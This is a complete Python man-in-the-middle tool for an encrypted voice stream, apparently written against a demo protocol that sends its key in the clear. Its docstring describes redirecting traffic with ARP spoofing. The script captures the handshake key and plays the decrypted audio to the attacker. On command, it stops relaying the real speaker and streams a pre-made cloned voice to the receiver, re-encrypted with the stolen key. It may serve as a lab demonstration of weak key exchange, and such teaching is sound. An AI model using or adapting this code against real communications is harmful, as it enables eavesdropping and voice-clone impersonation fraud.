#!/usr/bin/env python3
"""
live_mitm.py  —  live man-in-the-middle for the streamed voice.

The sender's stream reaches this machine (via ARP spoofing + the iptables
redirect, or by pointing the sender straight at us). We steal the in-clear key
from the handshake, then:

  * EAVESDROP: play what the sender is saying — NOISE until you decrypt (press d).
  * RELAY (passive): forward the real stream on to the receiver unchanged.
  * ACTIVE: stop forwarding the sender and instead stream a PRE-MADE CLONED voice
    to the receiver, re-encrypted with the stolen key (press a to toggle). The
    clone is generated beforehand, so the fake voice goes out live and instantly.

Usage:
    python3 live_mitm.py --receiver <RECEIVER_IP> [--listen 12348]
                         [--receiver-port 12348] [--clone cloned.wav] [--no-play]

Keys (press the letter then ENTER):
    d  toggle local decryption (eavesdrop: noise <-> clear)
    a  toggle the active attack (relay real voice <-> stream the clone)
"""
import argparse
import queue
import socket
import threading
import time

import numpy as np
import sounddevice as sd

import stream_proto as sp
import crypto_core


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--receiver", required=True, help="the real receiver's IP")
    ap.add_argument("--listen", type=int, default=12348, help="port the sender reaches us on")
    ap.add_argument("--receiver-port", type=int, default=12348)
    ap.add_argument("--clone", default=None, help="pre-made cloned voice WAV for the active attack")
    ap.add_argument("--no-play", action="store_true", help="do not play locally (no speaker)")
    args = ap.parse_args()

    state = {"decrypt": False, "active": False}
    clone_frames = None
    if args.clone:
        pcm = sp.wav_to_pcm16_mono(args.clone)
        clone_frames = sp.pcm_to_frames(pcm)
        print(f"[mitm] loaded clone '{args.clone}': {len(clone_frames)} frames ready.")

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", args.listen)); srv.listen(1)
    print(f"[mitm] listening on 0.0.0.0:{args.listen} — waiting for the sender's stream…")
    conn, addr = srv.accept()
    hs = sp.read_handshake(conn)
    if not hs:
        print("[mitm] no handshake; exiting."); return
    key, cipher = hs["key"], hs["cipher"]
    cname = crypto_core.CIPHER_NAMES.get(cipher, "?")
    print(f"[mitm] intercepted {cname} stream from {addr[0]}.")
    print(f"[mitm] 🔑 STOLEN KEY (sent in the clear) = {key.hex()}")

    # connect to the real receiver and forward the handshake
    try:
        fwd = socket.create_connection((args.receiver, args.receiver_port), timeout=10)
        sp.send_handshake(fwd, key, cipher, hs["rate"], hs["channels"])
        print(f"[mitm] relaying to the real receiver {args.receiver}:{args.receiver_port}")
    except Exception as exc:
        print(f"[mitm] could not reach receiver ({exc}); will eavesdrop only.")
        fwd = None

    # local playback (eavesdrop)
    q = queue.Queue(maxsize=50)
    stream = None
    if not args.no_play:
        def out_cb(outdata, frames, t, status):
            try:
                pcm = q.get_nowait()
            except queue.Empty:
                pcm = b"\x00" * (frames * 2 * sp.CHANNELS)
            arr = np.frombuffer(pcm, dtype="<i2"); need = frames * sp.CHANNELS
            if len(arr) < need:
                arr = np.concatenate([arr, np.zeros(need - len(arr), dtype="<i2")])
            outdata[:] = arr[:need].reshape(-1, sp.CHANNELS)
        try:
            stream = sd.OutputStream(samplerate=sp.SAMPLE_RATE, channels=sp.CHANNELS,
                                     dtype=sp.DTYPE, blocksize=sp.BLOCK, callback=out_cb)
            stream.start()
        except Exception as exc:
            print(f"[mitm] no local audio ({exc}); eavesdrop playback disabled.")

    # keyboard control
    def keys():
        print("[mitm] press  d<ENTER>=decrypt toggle   a<ENTER>=active-attack toggle")
        while True:
            try:
                c = input().strip().lower()
            except EOFError:
                return
            if c == "d":
                state["decrypt"] = not state["decrypt"]
                print(f"[mitm] eavesdrop: {'🔓 clear' if state['decrypt'] else '🔒 noise'}")
            elif c == "a":
                if state["active"] and clone_frames is None:
                    print("[mitm] no --clone loaded; cannot run the active attack.")
                else:
                    state["active"] = not state["active"]
                    print(f"[mitm] ACTIVE ATTACK: "
                          f"{'🗣️ streaming the CLONE to the receiver' if state['active'] else 'off (relaying real voice)'}")
    threading.Thread(target=keys, daemon=True).start()

    # clone streamer: while active, pace clone frames to the receiver in real time
    def clone_streamer():
        idx = 0
        dt = sp.BLOCK / sp.SAMPLE_RATE
        while True:
            if state["active"] and fwd is not None and clone_frames:
                try:
                    sp.send_frame(fwd, key, clone_frames[idx % len(clone_frames)], cipher)
                except Exception:
                    pass
                idx += 1
                time.sleep(dt)
            else:
                idx = 0
                time.sleep(0.05)
    threading.Thread(target=clone_streamer, daemon=True).start()

    # main loop: read sender frames, eavesdrop, relay-or-drop
    try:
        while True:
            frame = sp.read_frame(conn)
            if frame is None:
                print("[mitm] sender stream ended."); break
            nonce, tag, ct = frame
            # eavesdrop locally
            if stream is not None:
                if state["decrypt"]:
                    try:
                        pcm = sp.decrypt_frame(key, nonce, tag, ct, cipher)
                    except Exception:
                        pcm = ct
                else:
                    pcm = ct
                try:
                    q.put_nowait(pcm)
                except queue.Full:
                    pass
            # relay to receiver only when NOT running the active attack
            if fwd is not None and not state["active"]:
                try:
                    sp.send_raw_frame(fwd, nonce, tag, ct)
                except Exception as exc:
                    print(f"[mitm] relay failed: {exc}")
    except KeyboardInterrupt:
        pass
    finally:
        if stream is not None:
            stream.stop(); stream.close()
        conn.close(); srv.close()
        if fwd is not None:
            sp.end_stream(fwd); fwd.close()


if __name__ == "__main__":
    main()
